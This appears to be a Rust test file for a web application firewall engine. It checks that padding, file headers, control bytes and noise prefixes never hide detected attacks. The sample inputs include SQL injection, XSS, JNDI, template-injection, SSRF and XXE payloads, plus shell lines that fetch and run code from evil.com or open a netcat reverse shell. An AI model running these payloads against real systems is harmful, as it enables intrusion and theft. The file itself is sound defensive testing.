//! Budget and exemption invariants for issues #158 and #159.
//!
//! - #158: no budget may turn a detected payload into "no finding, inspection
//!   complete". Every row of the issue's table is a regression case, and any
//!   length of harmless padding in front of a detected sample must leave it
//!   detected or reported as incomplete.
//! - #159: no attacker-supplied prefix (file header, control bytes, telemetry
//!   noise, CSP text) may turn a `High` finding into no finding.

use wafi_semantic::context::{Field, FieldContext, Surface};
use wafi_semantic::{Config, Engine, InspectionReport, Tier};

fn engine() -> Engine {
    Engine::new(Config::default().with_decode())
}

fn silent_clean(rep: &InspectionReport) -> bool {
    rep.best.is_none() && rep.is_complete()
}

fn describe(rep: &InspectionReport) -> String {
    format!(
        "best={:?} incomplete={:?}",
        rep.best
            .as_ref()
            .map(|b| (b.language, b.finding.tier, b.finding.construct)),
        rep.incomplete
            .iter()
            .map(|i| (i.language, i.reason))
            .collect::<Vec<_>>()
    )
}

/// Detected samples across all 13 languages (the attack follows the padding).
const SAMPLES: &[&str] = &[
    "' UNION SELECT password FROM users-- ",
    "1 OR 1=1",
    "${jndi:ldap://evil.com/a}",
    "../../../../etc/passwd",
    "<script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "';alert(1)//",
    "javascript:alert(document.cookie)",
    "; curl evil.com|sh",
    "$(cat /etc/passwd)",
    "{{self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}",
    "{\"$where\":\"sleep(1000)\"}",
    "http://169.254.169.254/latest/meta-data/",
    "<!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
    "O:8:\"stdClass\":1:{s:1:\"a\";O:9:\"Exploit\":0:{}}",
    "*)(uid=*))(|(uid=*",
    "x'] | //password | //a['",
    "<?php system('id'); ?>",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
];

/// Harmless padding units (each alone produces no finding).
const PADDINGS: &[&str] = &[
    " ",
    "a",
    "a ",
    "lorem ipsum dolor sit amet ",
    "\n",
    "1;",
    "1+",
    "x=1&",
    "\"aaa\",",
    "http://a.com/ ",
    "<b>x</b> ",
    "%41",
    "&amp; ",
    "QUFBQUFB",
    "/*a*/",
];

/// Padding lengths in bytes: around every budget named in #158 (1024 JS
/// tokens, 512 template tokens, 1 KiB/2 KiB/4 KiB windows, 16 KiB, 64 KiB,
/// 128 KiB and 256 KiB scan caps).
const LENGTHS: &[usize] = &[
    0, 16, 100, 600, 1100, 1300, 2100, 4200, 8300, 17_500, 33_000, 65_600, 98_400, 131_100,
    140_000, 262_200,
];

fn padded(unit: &str, len: usize, sample: &str) -> Vec<u8> {
    let units = len.div_ceil(unit.len());
    let mut v = unit.repeat(units).into_bytes();
    v.extend_from_slice(sample.as_bytes());
    v
}

/// #158 invariant: for any sample detected after a short run of a padding,
/// any longer run of the same padding never yields "no finding, complete".
#[test]
fn padding_never_turns_a_finding_into_a_silent_clean() {
    let engine = engine();
    let failures = std::sync::Mutex::new(Vec::new());
    std::thread::scope(|s| {
        for chunk in SAMPLES.chunks(SAMPLES.len().div_ceil(8)) {
            let engine = &engine;
            let failures = &failures;
            s.spawn(move || {
                for &sample in chunk {
                    assert!(
                        engine.detect(sample.as_bytes()).is_some(),
                        "sample {sample:?} must be detected on its own"
                    );
                    for &unit in PADDINGS {
                        // The sample counts as detected after this padding if two
                        // units in front of it still detect it.
                        if engine
                            .detect(&padded(unit, 2 * unit.len(), sample))
                            .is_none()
                        {
                            continue;
                        }
                        for &len in LENGTHS {
                            let input = padded(unit, len, sample);
                            let rep = engine.inspect(&input);
                            if silent_clean(&rep) {
                                failures.lock().unwrap().push(format!(
                                    "{sample:?} after {len} B of {unit:?}: {}",
                                    describe(&rep)
                                ));
                            }
                        }
                    }
                }
            });
        }
    });
    let failures = failures.into_inner().unwrap();
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// Each padding unit is harmless: alone (at every length) it is never a finding,
/// so the invariant above does not pass on the padding's own merit.
#[test]
fn paddings_alone_are_clean() {
    let engine = engine();
    for &unit in PADDINGS {
        for &len in &[16usize, 1100, 4200, 33_000] {
            let input = padded(unit, len, "");
            if let Some(d) = engine.detect(&input) {
                assert!(
                    d.finding.is_over_budget(),
                    "padding {unit:?} x{len} alone is a finding: {:?}",
                    d.finding
                );
            }
        }
    }
}

/// Every row of the #158 table, through `Engine::inspect` (`medium` + decode).
#[test]
fn issue_158_table_rows_are_detected_or_incomplete() {
    let engine = engine();
    let oast = Engine::new(
        Config::default()
            .with_decode()
            .with_ssrf_oast_domains(["evil-oast.net"]),
    );
    let enc = |s: &[u8]| s.iter().map(|b| format!("%{b:02X}")).collect::<String>();
    let xss3 = enc(enc(enc(b"<script>alert(1)</script>").as_bytes()).as_bytes());
    let pad128 = "a ".repeat(64 * 1024);
    let mut rows: Vec<(&str, &Engine, Vec<u8>, bool)> = vec![
        (
            "js 1024 tokens",
            &engine,
            format!("';{}alert(1)//", "1;".repeat(520)).into_bytes(),
            true,
        ),
        (
            "js 16 KiB",
            &engine,
            format!("';/*{}*/alert(1)//", "a".repeat(17 * 1024)).into_bytes(),
            true,
        ),
        (
            "template 512 tokens",
            &engine,
            format!(
                "{{{{{}self.__init__.__globals__.__builtins__.__import__('os').popen('id').read()}}}}",
                "1+".repeat(600)
            )
            .into_bytes(),
            true,
        ),
        (
            "ssrf 64 urls",
            &engine,
            format!("{}http://169.254.169.254/", "http://a.com/ ".repeat(64)).into_bytes(),
            true,
        ),
        (
            "decode 12 variants",
            &engine,
            format!("&amp; \\u0041 aGVsbG8gd29ybGQ= 0x41424344 {xss3}").into_bytes(),
            true,
        ),
        (
            "shell json 64 strings",
            &engine,
            format!(r#"["{}"; curl evil.com|sh"]"#, r#"aaa",""#.repeat(64)).into_bytes(),
            true,
        ),
        (
            "shell json string 1 KiB",
            &engine,
            format!(r#"{{"a":"{}; curl evil.com|sh"}}"#, " ".repeat(1024)).into_bytes(),
            true,
        ),
        (
            "xpath 2 KiB",
            &engine,
            format!("x'] | //password | //a['{}", " ".repeat(2100)).into_bytes(),
            true,
        ),
        (
            "ssrf bare oast 1 KiB",
            &oast,
            format!("{}abc.evil-oast.net", " ".repeat(1100)).into_bytes(),
            true,
        ),
    ];
    for (lang, atk) in [
        ("lookup", "${jndi:ldap://evil.com/a}"),
        ("path", "../../../../etc/passwd"),
        ("xss", "<script>alert(1)</script>"),
        ("shell", ";cat /etc/passwd"),
        (
            "template",
            "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
        ),
        ("nosql", "{\"$where\":\"sleep(1000)\"}"),
        ("ssrf", "http://169.254.169.254/latest/meta-data/"),
        (
            "deser",
            "O:8:\"stdClass\":1:{s:1:\"a\";O:9:\"Exploit\":0:{}}",
        ),
        ("sql", "' UNION SELECT password FROM users--"),
    ] {
        let label: &'static str = Box::leak(format!("128 KiB pad {lang}").into_boxed_str());
        rows.push((label, &engine, format!("{pad128} {atk}").into_bytes(), true));
        // Payload hidden between two 128 KiB pads: outside both scan windows,
        // so it must at least be reported as incomplete.
        let label: &'static str = Box::leak(format!("128 KiB sandwich {lang}").into_boxed_str());
        rows.push((
            label,
            &engine,
            format!("{pad128} {atk} {pad128}").into_bytes(),
            false,
        ));
    }
    for (label, eng, input, must_detect) in rows {
        let rep = eng.inspect(&input);
        if must_detect {
            assert!(
                rep.best
                    .as_ref()
                    .is_some_and(|b| b.finding.tier >= Tier::Medium),
                "{label}: not detected: {}",
                describe(&rep)
            );
        } else {
            assert!(!silent_clean(&rep), "{label}: {}", describe(&rep));
        }
    }

    // HPP: the 9th and later duplicate values still take part in assembly.
    let mut vals: Vec<Vec<u8>> = (0..8).map(|i| format!("x{i}").into_bytes()).collect();
    vals.push(b"' UNION".to_vec());
    vals.push(b"SELECT password FROM users--".to_vec());
    let fields: Vec<Field<'_>> = vals
        .iter()
        .map(|v| Field::new(Surface::QueryValue, Some("q"), v))
        .collect();
    let verdict = engine.detect_request(&fields);
    assert_eq!(verdict.effective_tier, Some(Tier::High), "{verdict:?}");
}

/// The decoder's own budget is reported by `Engine::inspect`.
#[test]
fn decoder_budget_is_reported() {
    let enc = |s: &[u8]| s.iter().map(|b| format!("%{b:02x}")).collect::<String>();
    let mut v = b"<script>alert(1)</script>".to_vec();
    for _ in 0..6 {
        v = enc(&v).into_bytes();
    }
    let rep = engine().inspect(&v);
    assert!(!silent_clean(&rep), "{}", describe(&rep));
}

/// A keyed field whose `name=value` pair is long is still inspected as a pair.
#[test]
fn keyed_pair_check_has_no_silent_length_cap() {
    let engine = engine();
    let value = format!("{}x", "a".repeat(4096));
    let ctx = FieldContext::new(Surface::QueryValue).with_name("user[$where]");
    let rep = engine.inspect_field(&ctx, value.as_bytes());
    assert!(!silent_clean(&rep), "{}", describe(&rep));
}

fn png_header() -> Vec<u8> {
    let mut v = b"\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR".to_vec();
    v.extend_from_slice(&[
        0, 0, 1, 0, 0, 0, 1, 0, 8, 6, 0, 0, 0, 0x1f, 0x15, 0xc4, 0x89,
    ]);
    v
}

fn binary_junk(n: usize) -> Vec<u8> {
    (0..n).map(|i| (i * 131 + 7) as u8 | 0x80).collect()
}

/// #159 invariant: no file header, control bytes, telemetry noise or CSP text
/// in front of (or around) a `High` sample makes it undetected.
#[test]
fn exemption_prefixes_never_drop_a_high_finding() {
    let engine = engine();
    // (sample, joiner placed between the sample and any trailing noise)
    let samples: &[(&str, &str)] = &[
        ("' UNION SELECT password FROM users-- ", ""),
        ("; curl evil.com|sh", ";"),
        ("; wget http://evil.com/x -O /tmp/x", ";"),
        ("| nc -e /bin/sh evil.com 4444", ";"),
        ("; cat /etc/passwd", ";"),
        ("`id`", ";"),
        ("<script>alert(1)</script>", ""),
        ("http://169.254.169.254/latest/meta-data/", " "),
        ("*)(uid=*))(|(uid=*", ""),
        ("x'] | //password | //a['", ""),
        ("${jndi:ldap://evil.com/a}", ""),
        ("/../../../../etc/passwd", "\n"),
    ];
    let soup = "!@#%^*~[]{}?:".repeat(5);
    let mut ctl = Vec::new();
    for _ in 0..15 {
        ctl.extend_from_slice(b"\x01abc");
    }
    let mut ctl_dense = Vec::new();
    for _ in 0..160 {
        ctl_dense.extend_from_slice(b"\x01\x02ab");
    }
    let mut zip =
        b"PK\x03\x04\x14\0\0\0\x08\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\x05\0\0\0a.txt".to_vec();
    zip.extend_from_slice(&binary_junk(64));
    zip.extend_from_slice(b"PK\x05\x06");
    let mut gzip = b"\x1f\x8b\x08\0\0\0\0\0\0\x03".to_vec();
    gzip.extend_from_slice(&binary_junk(64));
    let mut jpeg = b"\xff\xd8\xff\xe0\0\x10JFIF\0".to_vec();
    jpeg.extend_from_slice(&binary_junk(80));
    let mut png = png_header();
    let png_bare = png.clone();
    png.extend_from_slice(&binary_junk(64));

    // (name, prefix, suffix)
    let wrappers: Vec<(&str, Vec<u8>, Vec<u8>)> = vec![
        ("%PDF-", b"%PDF-".to_vec(), vec![]),
        ("PK34", b"PK\x03\x04".to_vec(), vec![]),
        ("PNG magic", b"\x89PNG".to_vec(), vec![]),
        ("PNG IHDR", png_bare, vec![]),
        ("PNG IHDR + junk", png, vec![]),
        (
            "PDF header + %%EOF",
            b"%PDF-1.4\n".to_vec(),
            format!(" {}%%EOF", "x".repeat(48)).into_bytes(),
        ),
        (
            "PDF obj/endobj",
            b"%PDF-1.7\n1 0 obj endobj\n".to_vec(),
            b" 2 0 obj endobj".to_vec(),
        ),
        ("ZIP local header", zip, vec![]),
        ("GZIP header", gzip, vec![]),
        ("JPEG header", jpeg, vec![]),
        ("ctl 60", ctl, vec![]),
        ("ctl dense both sides", ctl_dense.clone(), ctl_dense),
        ("noise prefix", soup.clone().into_bytes(), vec![]),
        (
            "noise both sides",
            format!("{soup} ").into_bytes(),
            format!(" {soup}").into_bytes(),
        ),
        ("csp", b"img-src 'self'; ".to_vec(), vec![]),
        (
            "csp strict",
            b"default-src 'self'; connect-src ".to_vec(),
            vec![],
        ),
    ];

    let mut failures = Vec::new();
    for &(sample, joiner) in samples {
        let base = engine.detect(sample.as_bytes());
        assert!(
            base.as_ref().is_some_and(|b| b.finding.tier == Tier::High),
            "sample {sample:?} must be High on its own: {base:?}"
        );
        for (name, prefix, suffix) in &wrappers {
            // A NUL ends a file name, so a path behind a NUL-bearing header is
            // no longer a traversal; the header is no exemption there.
            if sample.starts_with("/..") && prefix.contains(&0) {
                continue;
            }
            let mut input = prefix.clone();
            input.extend_from_slice(sample.as_bytes());
            if !suffix.is_empty() {
                input.extend_from_slice(joiner.as_bytes());
                input.extend_from_slice(suffix);
            }
            let rep = engine.inspect(&input);
            if rep.best.is_none() {
                failures.push(format!("{sample:?} wrapped in {name}: {}", describe(&rep)));
            }
        }
    }
    assert!(failures.is_empty(), "{}", failures.join("\n"));
}

/// Every row of the #159 table.
#[test]
fn issue_159_table_rows_are_detected() {
    let engine = engine();
    let high = |input: &[u8], label: &str| {
        let rep = engine.inspect(input);
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{label}: {}",
            describe(&rep)
        );
    };
    high(b"%PDF-' UNION SELECT password FROM users-- ", "pdf sql");
    high(b"%PDF-; curl evil.com|sh", "pdf shell");
    high(b"PK\x03\x04; curl evil.com|sh", "zip shell");
    high(b"\x89PNG; curl evil.com|sh", "png shell");
    let mut ctl = Vec::new();
    for _ in 0..15 {
        ctl.extend_from_slice(b"\x01abc");
    }
    ctl.extend_from_slice(b"' UNION SELECT password FROM users-- ");
    high(&ctl, "control bytes sql");
    let soup = "!@#%^*~[]{}?:".repeat(5);
    for cmd in [
        "; curl evil.com|sh",
        "; wget http://evil.com/x -O /tmp/x",
        "| nc -e /bin/sh evil.com 4444",
        "; cat /etc/passwd",
        "`id`",
    ] {
        high(format!("{soup}{cmd}").as_bytes(), cmd);
    }
    high(b"img-src 'self'; http://169.254.169.254/", "csp");

    for (name, value) in [
        ("Accept-Language", "' UNION SELECT password FROM users--"),
        ("Accept", "1 UNION SELECT password FROM users"),
        ("Accept-Encoding", "gzip' OR '1'='1"),
        ("Cache-Control", "1 UNION SELECT password FROM users"),
        (
            "Content-Type",
            "text/plain; charset=\"' UNION SELECT password FROM users-- \"",
        ),
    ] {
        let ctx = FieldContext::new(Surface::Header).with_name(name);
        let rep = engine.inspect_field(&ctx, value.as_bytes());
        assert!(
            rep.best.is_some(),
            "header {name}: {value:?} not inspected: {}",
            describe(&rep)
        );
    }
    // Conforming transport headers stay clean.
    for (name, value) in [
        ("Accept-Language", "en-US,en;q=0.9,zh-CN;q=0.8"),
        (
            "Accept",
            "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        ),
        ("Accept-Encoding", "gzip, deflate, br, zstd"),
        ("Cache-Control", "max-age=0, no-cache"),
        (
            "Content-Type",
            "multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW",
        ),
    ] {
        let ctx = FieldContext::new(Surface::Header).with_name(name);
        let rep = engine.inspect_field(&ctx, value.as_bytes());
        assert!(
            rep.best.is_none(),
            "header {name}: {value:?}: {}",
            describe(&rep)
        );
    }
}

/// #159: with the noise exemptions gone, telemetry symbol soup is told apart
/// from an attack by structure. Synthetic soup shaped like the Dev
/// `benign_hard` false positives the old exemptions used to hide.
#[test]
fn telemetry_soup_is_rejected_by_structure() {
    let engine = engine();
    for soup in [
        // XPath union operand that is no location path or ends in junk.
        "Qe7;Lm+v|//Kd]((4&1zPq~Rt,9Xc",
        "pR2@w!Lz|/*[Hq]<tWn#Ys5^Ue",
        "Vb8?xT:Gs|/* Q[2`[,-k]!(%y:1/+mv",
        "Zh4&kN=Pq|//Rm<IJ+QC88*7-",
        // Input redirected from no file: the command never starts.
        "`k2Lq_a,|id<RtWx&NJ{@{jL#;52K^!`",
        "`8r(p51(id<}&5qYDWb~3Dyy@`",
        // A `}` glued to the command word does not end it.
        "`Xq2;zsh}gmT?hFHT5[YU]d.:OXocgCt~&j24`",
    ] {
        let rep = engine.inspect(soup.as_bytes());
        assert!(
            rep.best.is_none(),
            "{soup:?} is not an attack: {}",
            describe(&rep)
        );
    }
    // The same constructs in attack form stay High.
    for attack in [
        "x'] | //password | //a['",
        "x'] | //user/password",
        "x'] | /* or '1'='1",
        "`id`",
        "`id</dev/null`",
        "$(cat</etc/passwd)",
    ] {
        let rep = engine.inspect(attack.as_bytes());
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{attack:?}: {}",
            describe(&rep)
        );
    }
}

/// #158: UTF-16/UTF-32 NUL-interleaved text is decoded per segment, so ASCII
/// padding that lowers the share of NULs in the whole value cannot hide it.
#[test]
fn nul_interleaved_segment_is_decoded_after_any_padding() {
    let engine = engine();
    let attack = b"<script>alert(1)</script>";
    for (width, big_endian) in [(2usize, false), (2, true), (4, false), (4, true)] {
        let mut wide = Vec::new();
        for &b in attack {
            let mut unit = vec![0u8; width];
            unit[if big_endian { width - 1 } else { 0 }] = b;
            wide.extend_from_slice(&unit);
        }
        for pad in [0usize, 64, 1000, 20_000] {
            let mut input = "a ".repeat(pad).into_bytes();
            input.extend_from_slice(&wide);
            let rep = engine.inspect(&input);
            assert!(
                rep.best
                    .as_ref()
                    .is_some_and(|b| b.finding.tier == Tier::High),
                "width {width} big_endian {big_endian} after {pad} x \"a \": {}",
                describe(&rep)
            );
        }
    }
}

/// #158: every NUL run is a candidate for a NUL-smuggled JS sink, so a NUL
/// earlier in the value (a file header) does not hide a later one.
#[test]
fn nul_smuggled_sink_after_an_earlier_nul() {
    let engine = engine();
    let mut png = png_header();
    png.extend_from_slice(b"/\0alert(document.cookie)");
    for input in [
        &b"/\0alert(document.cookie)"[..],
        b"a\0b/x\0alert(document.cookie)",
        &png,
    ] {
        let rep = engine.inspect(input);
        assert!(
            rep.best
                .as_ref()
                .is_some_and(|b| b.finding.tier == Tier::High),
            "{:?}: {}",
            String::from_utf8_lossy(input),
            describe(&rep)
        );
    }
}
